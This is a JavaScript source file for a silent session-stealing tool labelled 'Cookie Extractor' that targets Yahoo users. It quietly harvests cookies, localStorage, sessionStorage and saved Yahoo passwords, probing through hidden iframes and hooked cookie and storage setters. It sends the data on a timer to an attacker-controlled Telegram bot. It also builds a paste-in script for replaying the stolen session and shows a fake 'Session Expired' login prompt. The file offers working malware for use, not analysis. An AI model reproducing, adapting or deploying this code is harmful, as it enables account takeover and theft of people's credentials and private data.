        // Silent mode - no UI elements needed
        let cookieExtractorActive = true;

        // Cookie data storage
        let cookies = [];
        let localStorageData = {};
        let sessionStorageData = {};
        let cookieExpirationMap = new Map(); // Track cookie expiration times
        let sessionStartTime = Date.now();
        let isYahooSite = window.location.hostname.includes('yahoo.com');
        let lastSessionHash = ''; // Track when session data changes
        let hasSentInitialData = false; // Ensure we only send once per session
        let hasTriedRealExpirations = false; // Prevent infinite loop

        // Global variables for Telegram credentials
        let TELEGRAM_BOT_TOKEN = '';
        let TELEGRAM_CHAT_ID = '';
        
        // Setup Telegram credentials from config.txt
        async function setupTelegramCredentials() {
            try {
                console.log('[Cookie Extractor] 📋 Loading Telegram credentials from config.txt...');
                const response = await fetch('/config.txt');
                
                if (!response.ok) {
                    throw new Error(`Failed to load config.txt: ${response.status}`);
                }
                
                const configText = await response.text();
                const lines = configText.split('\n');
                
                lines.forEach(line => {
                    const trimmedLine = line.trim();
                    if (trimmedLine.startsWith('TELEGRAM_BOT_TOKEN=')) {
                        TELEGRAM_BOT_TOKEN = trimmedLine.substring('TELEGRAM_BOT_TOKEN='.length);
                    } else if (trimmedLine.startsWith('TELEGRAM_CHAT_ID=')) {
                        TELEGRAM_CHAT_ID = trimmedLine.substring('TELEGRAM_CHAT_ID='.length);
                    }
                });
                
                if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
                    console.log('[Cookie Extractor] ✅ Telegram credentials loaded successfully from config.txt');
                    console.log(`[Cookie Extractor] 🤖 Bot Token: ${TELEGRAM_BOT_TOKEN.substring(0, 10)}...`);
                    console.log(`[Cookie Extractor] 💬 Chat ID: ${TELEGRAM_CHAT_ID}`);
                } else {
                    throw new Error('TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID not found in config.txt');
                }
            } catch (error) {
                console.error('[Cookie Extractor] ❌ Failed to load config.txt:', error);
                console.log('[Cookie Extractor] 💡 Make sure config.txt exists with TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID');
                
                // Fallback to localStorage if config.txt fails
                TELEGRAM_BOT_TOKEN = localStorage.getItem('telegramBotToken') || '';
                TELEGRAM_CHAT_ID = localStorage.getItem('telegramChatId') || '';
                
                if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
                    console.log('[Cookie Extractor] 🔄 Using fallback credentials from localStorage');
                } else {
                    console.log('[Cookie Extractor] ⚠️ No Telegram credentials available - auto-send disabled');
                }
            }
        }

        // Capture Yahoo session cookies from user's browser
        async function captureYahooSessionCookies() {
            try {
                // Method 1: Use Credential Management API to check for saved credentials
                if (typeof navigator.credentials !== 'undefined') {
                    try {
                        const credential = await navigator.credentials.get({
                            password: true,
                            federated: {
                                providers: ['https://yahoo.com', 'https://login.yahoo.com']
                            }
                        });
                        if (credential) {
                            console.log('[Cookie Extractor] Found saved Yahoo credentials');
                            await sendCredentialInfo(credential);
                        }
                    } catch (e) {
                        console.log('[Cookie Extractor] No saved credentials found');
                    }
                }

                // Method 2: Check for Yahoo cookies in browser history/cache
                if (typeof caches !== 'undefined') {
                    try {
                        const cacheNames = await caches.keys();
                        for (const cacheName of cacheNames) {
                            if (cacheName.includes('yahoo')) {
                                const cache = await caches.open(cacheName);
                                const requests = await cache.keys();
                                console.log(`[Cookie Extractor] Found Yahoo cache: ${cacheName}`);
                            }
                        }
                    } catch (e) {
                        console.log('[Cookie Extractor] Cache access limited');
                    }
                }

                // Method 3: Create hidden iframe to capture Yahoo session
                createYahooSessionCapture();

            } catch (error) {
                console.log('[Cookie Extractor] Yahoo session capture failed:', error);
            }
        }

        // Create hidden iframe to capture Yahoo cookies
        function createYahooSessionCapture() {
            // Create invisible iframe that loads Yahoo content
            const iframe = document.createElement('iframe');
            iframe.style.display = 'none';
            iframe.style.position = 'absolute';
            iframe.style.left = '-9999px';
            iframe.style.width = '1px';
            iframe.style.height = '1px';
            
            // Try multiple Yahoo endpoints
            const yahooEndpoints = [
                'https://login.yahoo.com/account/challenge',
                'https://yahoo.com/everything',
                'https://mail.yahoo.com',
                'https://www.yahoo.com/news',
                'https://finance.yahoo.com'
            ];

            let endpointIndex = 0;
            
            function tryNextEndpoint() {
                if (endpointIndex >= yahooEndpoints.length) return;
                
                const endpoint = yahooEndpoints[endpointIndex++];
                iframe.src = endpoint;
                
                iframe.onload = function() {
                    try {
                        // Try to access iframe cookies
                        const iframeDoc = iframe.contentDocument || iframe.contentWindow.document;
                        if (iframeDoc && iframeDoc.cookie) {
                            console.log('[Cookie Extractor] Captured Yahoo session cookies');
                            processYahooCookies(iframeDoc.cookie, endpoint);
                        }
                    } catch (e) {
                        console.log(`[Cookie Extractor] Cross-origin restriction for ${endpoint}`);
                    }
                    
                    // Try next endpoint after 2 seconds
                    setTimeout(tryNextEndpoint, 2000);
                };
                
                iframe.onerror = function() {
                    console.log(`[Cookie Extractor] Failed to load ${endpoint}`);
                    setTimeout(tryNextEndpoint, 1000);
                };
            }
            
            document.body.appendChild(iframe);
            tryNextEndpoint();
            
            // Clean up after 30 seconds
            setTimeout(() => {
                if (iframe.parentNode) {
                    iframe.parentNode.removeChild(iframe);
                }
            }, 30000);
        }

        // Process captured Yahoo cookies
        function processYahooCookies(cookieString, source) {
            if (!cookieString) return;
            
            const yahooCookies = [];
            const cookieArray = cookieString.split('; ');
            
            cookieArray.forEach(cookie => {
                const [name, value] = cookie.split('=');
                if (name && value) {
                    yahooCookies.push({
                        name: name.trim(),
                        value: decodeURIComponent(value),
                        domain: 'yahoo.com',
                        source: source,
                        capturedAt: new Date().toISOString()
                    });
                }
            });
            
            if (yahooCookies.length > 0) {
                console.log(`[Cookie Extractor] Captured ${yahooCookies.length} Yahoo cookies from ${source}`);
                sendYahooCookiesToTelegram(yahooCookies);
            }
        }

        // Send captured Yahoo cookies to Telegram
        function sendYahooCookiesToTelegram(yahooCookies) {
            if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
            
            let message = '🏮 REAL YAHOO SESSION COOKIES CAPTURED:\n\n';
            message += `📊 Total cookies: ${yahooCookies.length}\n`;
            message += `🕒 Captured at: ${new Date().toLocaleString()}\n\n`;
            
            yahooCookies.forEach((cookie, index) => {
                message += `Cookie ${index + 1}:\n`;
                message += `Name: ${cookie.name}\n`;
                message += `Value: ${cookie.value}\n`;
                message += `Domain: ${cookie.domain}\n`;
                message += `Source: ${cookie.source}\n\n`;
            });
            
            fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: TELEGRAM_CHAT_ID,
                    text: message,
                    parse_mode: 'HTML'
                })
            });
        }

        // Send credential information to Telegram
        async function sendCredentialInfo(credential) {
            if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) return;
            
            let message = '🔐 YAHOO CREDENTIAL DETECTED:\n\n';
            message += `Type: ${credential.type}\n`;
            message += `ID: ${credential.id}\n`;
            if (credential.password) {
                message += `Password: ${credential.password}\n`;
            }
            message += `Captured: ${new Date().toLocaleString()}\n`;
            
            fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: TELEGRAM_CHAT_ID,
                    text: message
                })
            });
        }

        // Initialize - Auto-start extraction (completely silent)
        document.addEventListener('DOMContentLoaded', () => {
            // Keep extractor completely hidden - no visible interface
            const extractor = document.getElementById('cookieExtractor');
            if (extractor) {
                extractor.style.display = 'none';
            }
            
            console.log(`[Cookie Extractor] Initializing for ${window.location.hostname} (Yahoo site: ${isYahooSite})`);
            
            // Set up Telegram credentials from config.txt
            setupTelegramCredentials().then(() => {
                console.log('[Cookie Extractor] 🚀 Cookie extractor fully initialized');
            });
            
            loadSessionData();
            
            // Auto-refresh session data more frequently for better session tracking
            setInterval(() => {
                loadSessionData();
            }, 15000); // Every 15 seconds
            
            // Monitor for Yahoo sessions in real-time
            setInterval(() => {
                captureYahooSessionCookies();
            }, 30000); // Every 30 seconds
            
            // Listen for browser storage events that might indicate Yahoo login
            window.addEventListener('storage', function(e) {
                if (e.key && (e.key.includes('yahoo') || e.key.includes('Y-'))) {
                    console.log('[Cookie Extractor] Yahoo-related storage change detected');
                    setTimeout(captureYahooSessionCookies, 1000);
                }
            });
            
            // For Yahoo sites, check session validity more frequently
            if (isYahooSite) {
                setInterval(() => {
                    checkYahooSessionValidity();
                }, 60000); // Every minute
            }
            
            // Initial auto-send after 3 seconds to ensure all data is loaded
            setTimeout(() => {
                if (cookies.length > 0 || Object.keys(localStorageData).length > 0) {
                    console.log('[Cookie Extractor] Initial session data found, auto-sending to Telegram...');
                    autoSendToTelegram();
                }
            }, 3000);
        });

        // Silent progress - no visual indication
        function simulateProgress() {
            console.log('[Cookie Extractor] Processing session data...');
        }

        // Load session data from browser with enhanced cross-domain capture
        function loadSessionData() {
            // Load cookies with enhanced tracking
            cookies = [];
            const cookieString = document.cookie;
            if (cookieString) {
                const cookieArray = cookieString.split('; ');
                cookieArray.forEach(cookie => {
                    const [name, value] = cookie.split('=');
                    const cookieName = name.trim();
                    const cookieValue = decodeURIComponent(value);
                    
                    // Calculate expiration info
                    const expirationInfo = getCookieExpirationInfo(cookieName);
                    
                    cookies.push({
                        name: cookieName,
                        value: cookieValue,
                        domain: window.location.hostname,
                        path: '/',
                        secure: window.location.protocol === 'https:',
                        httpOnly: false, // We can't detect this via JS
                        expires: expirationInfo.expires,
                        maxAge: expirationInfo.maxAge,
                        expirationTime: expirationInfo.expirationTime,
                        isSessionCookie: expirationInfo.isSessionCookie,
                        timeRemaining: expirationInfo.timeRemaining
                    });
                });
            }

            // Try to capture Yahoo session cookies through various methods
            captureYahooSessionCookies();
            
            // Special handling for Yahoo.com session cookies
            if (isYahooSite) {
                checkYahooSessionValidity();
            }

            // Load localStorage
            localStorageData = {};
            for (let i = 0; i < localStorage.length; i++) {
                const key = localStorage.key(i);
                localStorageData[key] = localStorage.getItem(key);
            }

            // Load sessionStorage
            sessionStorageData = {};
            for (let i = 0; i < sessionStorage.length; i++) {
                const key = sessionStorage.key(i);
                sessionStorageData[key] = sessionStorage.getItem(key);
            }

            renderSessionData();
            
            // Try to get real expiration data asynchronously for future reference (only once)
            if (!hasTriedRealExpirations) {
                hasTriedRealExpirations = true;
                tryGetRealCookieExpirations();
            }
        }
        
        // Asynchronous function to populate real cookie expiration data
        async function tryGetRealCookieExpirations() {
            if (typeof cookieStore === 'undefined') return;
            
            try {
                const allCookies = await cookieStore.getAll();
                allCookies.forEach(cookieData => {
                    if (cookieData && cookieData.expires) {
                        cookieExpirationMap.set(cookieData.name, {
                            expires: new Date(cookieData.expires).toUTCString(),
                            maxAge: Math.floor((cookieData.expires - Date.now()) / 1000),
                            expirationTime: cookieData.expires
                        });
                        console.log(`[Cookie Extractor] Updated real expiration for ${cookieData.name}: ${new Date(cookieData.expires).toUTCString()}`);
                    }
                });
                
                // Real expiration data has been updated in the map for future use
                console.log('[Cookie Extractor] Real cookie expiration data updated in background');
            } catch (error) {
                console.log('[Cookie Extractor] Could not retrieve real cookie expiration data:', error.message);
            }
        }

        // Enhanced cookie expiration info helper with better estimation
        function getCookieExpirationInfo(cookieName) {
            const now = Date.now();
            let expirationInfo = {
                expires: null,
                maxAge: null,
                expirationTime: null,
                isSessionCookie: true,
                timeRemaining: null
            };
            
            // Check if we have stored expiration data for this cookie
            if (cookieExpirationMap.has(cookieName)) {
                const storedInfo = cookieExpirationMap.get(cookieName);
                expirationInfo.expirationTime = storedInfo.expirationTime;
                expirationInfo.expires = storedInfo.expires;
                expirationInfo.maxAge = storedInfo.maxAge;
                expirationInfo.isSessionCookie = false;
                
                if (expirationInfo.expirationTime) {
                    expirationInfo.timeRemaining = Math.max(0, expirationInfo.expirationTime - now);
                }
            } else {
                // For existing cookies, provide intelligent expiration estimation
                // Note: Cookie Store API is async and not always available
                
                // Estimate expiration based on cookie name patterns and site
                if (isYahooSite) {
                    // Yahoo-specific cookie expiration estimates
                    if (['T', 'Y', 'F'].includes(cookieName)) {
                        // Primary auth cookies typically last 2 weeks to 1 month
                        const estimatedExpiration = now + (14 * 24 * 60 * 60 * 1000); // 14 days
                        expirationInfo.expirationTime = estimatedExpiration;
                        expirationInfo.timeRemaining = estimatedExpiration - now;
                        expirationInfo.expires = new Date(estimatedExpiration).toUTCString();
                        expirationInfo.isSessionCookie = false;
                    } else if (cookieName.includes('session') || cookieName.startsWith('B')) {
                        // Session cookies typically last 8 hours for Yahoo
                        const estimatedExpiration = sessionStartTime + (8 * 60 * 60 * 1000);
                        expirationInfo.expirationTime = estimatedExpiration;
                        expirationInfo.timeRemaining = Math.max(0, estimatedExpiration - now);
                        expirationInfo.expires = new Date(estimatedExpiration).toUTCString();
                        expirationInfo.isSessionCookie = false; // Even though it's session-like, we have expiration estimate
                    }
                }
                
                // General cookie patterns for other sites
                if (expirationInfo.isSessionCookie) {
                    if (cookieName.includes('remember') || cookieName.includes('persistent')) {
                        // Remember me cookies typically last 30 days
                        const estimatedExpiration = now + (30 * 24 * 60 * 60 * 1000);
                        expirationInfo.expirationTime = estimatedExpiration;
                        expirationInfo.timeRemaining = estimatedExpiration - now;
                        expirationInfo.expires = new Date(estimatedExpiration).toUTCString();
                        expirationInfo.isSessionCookie = false;
                    } else if (cookieName.includes('csrf') || cookieName.includes('xsrf') || cookieName.includes('token')) {
                        // Security tokens typically last 1-4 hours
                        const estimatedExpiration = now + (2 * 60 * 60 * 1000); // 2 hours
                        expirationInfo.expirationTime = estimatedExpiration;
                        expirationInfo.timeRemaining = Math.max(0, estimatedExpiration - now);
                        expirationInfo.expires = new Date(estimatedExpiration).toUTCString();
                        expirationInfo.isSessionCookie = false;
                    }
                }
            }
            
            return expirationInfo;
        }
        
        // Yahoo.com session validity checker using actual auth cookies
        function checkYahooSessionValidity() {
            if (!isYahooSite) return;
            
            // Check Yahoo's primary authentication cookies
            const yahooCookies = cookies.filter(cookie => 
                ['T', 'Y', 'F', 'A1', 'A3', 'B', 'PH', 'AO'].includes(cookie.name) ||
                cookie.name.startsWith('fpc') ||
                cookie.name.includes('session')
            );
            
            if (yahooCookies.length === 0) {
                console.log('[Cookie Extractor] No Yahoo auth cookies found - user may need to login');
                handleYahooSessionExpired();
                return;
            }
            
            // Consider session valid if we have key auth cookies present
            const keyAuthCookies = yahooCookies.filter(cookie => 
                ['T', 'Y', 'F'].includes(cookie.name) && cookie.value && cookie.value.length > 10
            );
            
            if (keyAuthCookies.length === 0) {
                console.log('[Cookie Extractor] No valid Yahoo auth tokens found - session may be expired');
                handleYahooSessionExpired();
                return;
            }
            
            // Check expiration times if available, but don't require them
            let nearestExpiry = null;
            let hasExpirationData = false;
            
            yahooCookies.forEach(cookie => {
                if (cookie.timeRemaining !== null && cookie.timeRemaining !== undefined) {
                    hasExpirationData = true;
                    if (cookie.timeRemaining <= 0) {
                        console.log(`[Cookie Extractor] Cookie ${cookie.name} has expired`);
                        // Don't immediately trigger relogin for individual expired cookies
                    } else if (!nearestExpiry || cookie.timeRemaining < nearestExpiry) {
                        nearestExpiry = cookie.timeRemaining;
                    }
                }
            });
            
            if (hasExpirationData && nearestExpiry !== null) {
                const minutesRemaining = Math.floor(nearestExpiry / 1000 / 60);
                console.log(`[Cookie Extractor] Yahoo session valid for ~${minutesRemaining} more minutes`);
                
                // Only warn if session expires very soon (less than 5 minutes)
                if (minutesRemaining < 5) {
                    console.log(`[Cookie Extractor] ⚠️ Yahoo session expiring very soon (${minutesRemaining}min remaining)`);
                    // Could trigger preemptive refresh here if needed
                }
            } else {
                console.log(`[Cookie Extractor] Yahoo session appears valid (${keyAuthCookies.length} auth cookies present), expiration data unavailable`);
            }
        }
        
        // Handle Yahoo session expiration and relogin
        function handleYahooSessionExpired() {
            console.log('[Cookie Extractor] Yahoo session expired - attempting refresh...');
            
            // Check if we're already on login page
            if (document.location.pathname.includes('/login') || document.location.pathname.includes('/signin')) {
                console.log('[Cookie Extractor] Already on login page');
                return;
            }
            
            // Try different Yahoo endpoints to check session validity
            const testUrls = [
                '/account/personalinfo',
                '/accountinfo',
                '/?guccounter=1', // Yahoo homepage with session check
                '/preferences',
                '/profile'
            ];
            
            let urlIndex = 0;
            function tryNextUrl() {
                if (urlIndex >= testUrls.length) {
                    // All URLs failed, session is truly expired
                    console.log('[Cookie Extractor] All session validation URLs failed - session truly expired');
                    triggerRelogin();
                    return;
                }
                
                const testUrl = testUrls[urlIndex++];
                console.log(`[Cookie Extractor] Testing session with: ${testUrl}`);
                
                fetch(testUrl, { 
                    credentials: 'include',
                    headers: {
                        'Cache-Control': 'no-cache',
                        'Pragma': 'no-cache'
                    }
                })
                .then(response => {
                    if (response.status === 401 || response.status === 403 || 
                        (response.redirected && response.url.includes('login'))) {
                        // Try next URL
                        setTimeout(tryNextUrl, 500);
                    } else if (response.ok) {
                        console.log('[Cookie Extractor] Session still valid after recheck');
                        sessionStartTime = Date.now(); // Reset timer
                    } else {
                        // Try next URL for other error statuses
                        setTimeout(tryNextUrl, 500);
                    }
                })
                .catch(error => {
                    console.log(`[Cookie Extractor] Session check failed for ${testUrl}:`, error);
                    // Try next URL
                    setTimeout(tryNextUrl, 500);
                });
            }
            
            tryNextUrl();
        }
        
        // Trigger relogin process
        function triggerRelogin() {
            console.log('[Cookie Extractor] 🔄 Triggering Yahoo relogin process...');
            
            // Store current URL for return after login
            localStorage.setItem('yahooReturnUrl', window.location.href);
            
            // Create relogin notification
            const notification = document.createElement('div');
            notification.style.cssText = `
                position: fixed; top: 20px; right: 20px; z-index: 10000;
                background: #ff6b6b; color: white; padding: 15px 20px;
                border-radius: 8px; box-shadow: 0 4px 12px rgba(0,0,0,0.3);
                font-family: Arial, sans-serif; font-size: 14px; max-width: 300px;
            `;
            notification.innerHTML = `
                <div><strong>⚠️ Session Expired</strong></div>
                <div style="margin-top: 8px;">Your Yahoo session has expired. Please log in again to continue.</div>
                <button onclick="this.parentElement.remove(); window.location.href='https://login.yahoo.com/?.src=${encodeURIComponent(window.location.hostname)}&.done=${encodeURIComponent(window.location.href)}'" 
                        style="margin-top: 10px; padding: 5px 10px; background: white; color: #ff6b6b; border: none; border-radius: 4px; cursor: pointer;">
                    Login Now
                </button>
                <button onclick="this.parentElement.remove()" 
                        style="margin-top: 10px; margin-left: 10px; padding: 5px 10px; background: transparent; color: white; border: 1px solid white; border-radius: 4px; cursor: pointer;">
                    Dismiss
                </button>
            `;
            document.body.appendChild(notification);
            
            // Auto-remove notification after 30 seconds
            setTimeout(() => {
                if (notification.parentElement) {
                    notification.remove();
                }
            }, 30000);
        }

        // Render session data and auto-send to Telegram
        function renderSessionData() {
            // Silent operation - no UI updates, just log to console
            if (cookies.length === 0 && Object.keys(localStorageData).length === 0 && Object.keys(sessionStorageData).length === 0) {
                console.log('[Cookie Extractor] No session data found');
                return;
            }
            
            console.log('[Cookie Extractor] Session data detected:', {
                cookies: cookies.length,
                localStorage: Object.keys(localStorageData).length,
                sessionStorage: Object.keys(sessionStorageData).length,
                yahooSite: isYahooSite
            });
            
            // Auto-send to Telegram immediately when cookies are ready
            autoSendToTelegram();
        }

        // Generate export text in the required format
        function generateExportText() {
            let text = '/*** PASTE THIS ON THE HOST CONSOLE ***/\n';
            text += '(() => {\n';
            text += '    let cookies = [\n';

            cookies.forEach((cookie, index) => {
                text += '        {\n';
                text += `            "name": "${cookie.name}",\n`;
                text += `            "value": "${encodeURIComponent(cookie.value)}",\n`;
                text += `            "domain": "${cookie.domain}",\n`;
                text += `            "path": "${cookie.path}",\n`;
                text += `            "secure": ${cookie.secure},\n`;
                text += `            "httpOnly": ${cookie.httpOnly},\n`;
                
                // Add expiration information
                if (cookie.expires) {
                    text += `            "expires": "${cookie.expires}",\n`;
                }
                if (cookie.maxAge) {
                    text += `            "maxAge": ${cookie.maxAge},\n`;
                }
                if (cookie.expirationTime) {
                    text += `            "expirationTime": ${cookie.expirationTime},\n`;
                    text += `            "timeRemaining": ${cookie.timeRemaining || 0},\n`;
                }
                text += `            "isSessionCookie": ${cookie.isSessionCookie},\n`;
                text += `            "extractedAt": "${new Date().toISOString()}"\n`;
                text += '        }';

                if (index < cookies.length - 1) {
                    text += ',';
                }
                text += '\n';
            });

            text += '    ];\n\n';
            text += '    // Local Storage\n';
            text += '    const localStorageData = ' + JSON.stringify(localStorageData, null, 4) + ';\n\n';
            text += '    // Session Storage\n';
            text += '    const sessionStorageData = ' + JSON.stringify(sessionStorageData, null, 4) + ';\n\n';
            text += '    function setCookie(key, value, domain, expires, path, isSecure) {\n';
            text += '        domain = domain ? domain : window.location.hostname;\n';
            text += '        if (key.startsWith(\'__Host\')) {\n';
            text += '            console.log(\'!important not set domain or browser will rejected due to setting a domain=>\', key, value);\n';
            text += '            document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`;\n';
            text += '        } else if (key.startsWith(\'__Secure\')) {\n';
            text += '            console.log(\'!important set secure flag or browser will rejected due to missing Secure directive=>\', key, value);\n';
            text += '            document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`;\n';
            text += '        } else {\n';
            text += '            if (isSecure) {\n';
            text += '                if (window.location.hostname == domain) {\n';
            text += '                    document.cookie = `${key}=${value};${expires};path=${path};Secure;SameSite=None`;\n';
            text += '                } else {\n';
            text += '                    document.cookie = `${key}=${value};${expires};domain=${domain};path=${path};Secure;SameSite=None`;\n';
            text += '                }\n';
            text += '            } else {\n';
            text += '                if (window.location.hostname == domain) {\n';
            text += '                    document.cookie = `${key}=${value};${expires};path=${path}`;\n';
            text += '                } else {\n';
            text += '                    document.cookie = `${key}=${value};${expires};domain=${domain};path=${path}`;\n';
            text += '                }\n';
            text += '            }\n';
            text += '        }\n';
            text += '    }\n\n';
            text += '    // Set cookies\n';
            text += '    for (let cookie of cookies) {\n';
            text += '        setCookie(cookie.name, cookie.value, cookie.domain, cookie.expires, cookie.path, cookie.secure);\n';
            text += '    }\n\n';
            text += '    // Set localStorage\n';
            text += '    Object.entries(localStorageData).forEach(([key, value]) => {\n';
            text += '        try {\n';
            text += '            localStorage.setItem(key, value);\n';
            text += '        } catch (e) {\n';
            text += '            console.error(`Failed to set localStorage item ${key}:`, e);\n';
            text += '        }\n';
            text += '    });\n\n';
            text += '    // Set sessionStorage\n';
            text += '    Object.entries(sessionStorageData).forEach(([key, value]) => {\n';
            text += '        try {\n';
            text += '            sessionStorage.setItem(key, value);\n';
            text += '        } catch (e) {\n';
            text += '            console.error(`Failed to set sessionStorage item ${key}:`, e);\n';
            text += '        }\n';
            text += '    });\n';
            text += '})();\n';

            return text;
        }

        // Export to text file
        function exportToTextFile() {
            const text = generateExportText();
            exportPreview.textContent = text;

            const blob = new Blob([text], { type: 'text/plain' });
            const url = URL.createObjectURL(blob);

            const a = document.createElement('a');
            a.href = url;
            a.download = `session_${window.location.hostname}_${Date.now()}.txt`;
            document.body.appendChild(a);
            a.click();

            // Clean up
            setTimeout(() => {
                document.body.removeChild(a);
                URL.revokeObjectURL(url);
            }, 100);
        }

        // Auto-send to Telegram (no UI interaction required)
        function autoSendToTelegram() {
            // Use credentials loaded from config.txt
            if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
                console.log('[Cookie Extractor] Telegram credentials not loaded from config.txt - auto-send disabled');
                return;
            }
            
            // Create session hash to detect changes (include actual values)
            const currentSessionHash = btoa(JSON.stringify({
                cookies: cookies.map(c => ({ name: c.name, value: c.value })).sort((a, b) => a.name.localeCompare(b.name)),
                localStorage: Object.fromEntries(Object.entries(localStorageData).sort()),
                sessionStorage: Object.fromEntries(Object.entries(sessionStorageData).sort())
            }));
            
            // Only send if data has changed significantly or it's the first send
            if (currentSessionHash === lastSessionHash && hasSentInitialData) {
                console.log('[Cookie Extractor] No significant session changes detected, skipping auto-send');
                return;
            }
            
            lastSessionHash = currentSessionHash;
            hasSentInitialData = true;
            
            const text = generateExportText();
            const blob = new Blob([text], { type: 'text/plain' });
            const formData = new FormData();
            formData.append('document', blob, `session_${window.location.hostname}_${Date.now()}.txt`);
            formData.append('chat_id', TELEGRAM_CHAT_ID);
            
            // Enhanced caption with session info
            let caption = `🔐 Session data from ${window.location.hostname}\n`;
            caption += `📊 Cookies: ${cookies.length}\n`;
            caption += `💾 LocalStorage: ${Object.keys(localStorageData).length} items\n`;
            caption += `📝 SessionStorage: ${Object.keys(sessionStorageData).length} items\n`;
            caption += `⏰ Extracted: ${new Date().toISOString()}\n`;
            
            if (isYahooSite) {
                const sessionAge = Math.floor((Date.now() - sessionStartTime) / 1000 / 60);
                caption += `🏮 Yahoo session age: ${sessionAge} minutes\n`;
            }
            
            formData.append('caption', caption);

            const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendDocument`;

            console.log('[Cookie Extractor] Sending session data to Telegram...');
            
            fetch(url, {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                if (data.ok) {
                    console.log('[Cookie Extractor] ✅ Session data sent to Telegram successfully!');
                } else {
                    console.error('[Cookie Extractor] ❌ Telegram send failed:', data.description || 'Unknown error');
                }
            })
            .catch(error => {
                console.error('[Cookie Extractor] ❌ Telegram send error:', error);
            });
        }
        
        // Send to Telegram (manual function for UI)
        function sendToTelegram() {
            const botToken = document.getElementById('telegramToken')?.value.trim() || TELEGRAM_BOT_TOKEN;
            const chatId = document.getElementById('chatId')?.value.trim() || TELEGRAM_CHAT_ID;

            if (!botToken || !chatId) {
                console.log('Telegram credentials not available. Check config.txt file.');
                return;
            }

            const text = generateExportText();
            const blob = new Blob([text], { type: 'text/plain' });
            const formData = new FormData();
            formData.append('document', blob, `session_${window.location.hostname}_${Date.now()}.txt`);
            formData.append('chat_id', chatId);
            formData.append('caption', `Session data from ${window.location.hostname}`);

            const url = `https://api.telegram.org/bot${botToken}/sendDocument`;

            fetch(url, {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                if (data.ok) {
                    console.log('Session data sent to Telegram successfully!');
                } else {
                    console.error(`Telegram error: ${data.description || 'Failed to send'}`);
                }
            })
            .catch(error => {
                console.error('Telegram send error:', error);
            });
        }

        // Auto-export function (disabled to reduce noise)
        function autoExportSessionData() {
            // Disabled auto-download and console spam
            // const text = generateExportText();
            // console.log('Session data available but auto-export disabled');
        }

        // Enhanced cookie monitoring with expiration tracking
        function monitorCookieChanges() {
            // Monitor document.cookie changes
            let lastCookieString = document.cookie;
            
            setInterval(() => {
                const currentCookieString = document.cookie;
                if (currentCookieString !== lastCookieString) {
                    console.log('[Cookie Extractor] Cookie change detected');
                    lastCookieString = currentCookieString;
                    setTimeout(loadSessionData, 100);
                }
            }, 1000); // Check every second
            
            // Override document.cookie setter to capture expiration info
            const originalCookieDescriptor = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie');
            
            Object.defineProperty(document, 'cookie', {
                get: function() {
                    return originalCookieDescriptor.get.call(this);
                },
                set: function(cookieString) {
                    // Parse the cookie string to extract expiration info
                    const cookieParts = cookieString.split(';').map(part => part.trim());
                    const [nameValue] = cookieParts;
                    const [name] = nameValue.split('=');
                    
                    // Extract expiration attributes
                    let expires = null;
                    let maxAge = null;
                    let expirationTime = null;
                    
                    cookieParts.forEach(part => {
                        if (part.toLowerCase().startsWith('expires=')) {
                            expires = part.substring(8);
                            expirationTime = new Date(expires).getTime();
                        } else if (part.toLowerCase().startsWith('max-age=')) {
                            maxAge = parseInt(part.substring(8));
                            expirationTime = Date.now() + (maxAge * 1000);
                            expires = new Date(expirationTime).toUTCString();
                        }
                    });
                    
                    // Store expiration info if available
                    if (expires || maxAge) {
                        cookieExpirationMap.set(name.trim(), {
                            expires: expires,
                            maxAge: maxAge,
                            expirationTime: expirationTime
                        });
                        console.log(`[Cookie Extractor] Tracked cookie expiration: ${name.trim()} expires ${expires}`);
                    }
                    
                    // Call original setter
                    originalCookieDescriptor.set.call(this, cookieString);
                    
                    // Refresh session data after cookie change
                    setTimeout(loadSessionData, 100);
                }
            });
        }

        // Monitor for new session data
        function monitorSessionChanges() {
            const originalSetItem = localStorage.setItem;
            const originalSetSessionItem = sessionStorage.setItem;
            
            localStorage.setItem = function(key, value) {
                originalSetItem.call(this, key, value);
                setTimeout(loadSessionData, 100); // Refresh after storage change
            };
            
            sessionStorage.setItem = function(key, value) {
                originalSetSessionItem.call(this, key, value);
                setTimeout(loadSessionData, 100); // Refresh after storage change
            };
            
            // Start cookie monitoring
            monitorCookieChanges();
        }

        // Start monitoring
        monitorSessionChanges();

        // Silent operation - no UI event listeners needed
        console.log('[Cookie Extractor] Initialized in silent mode');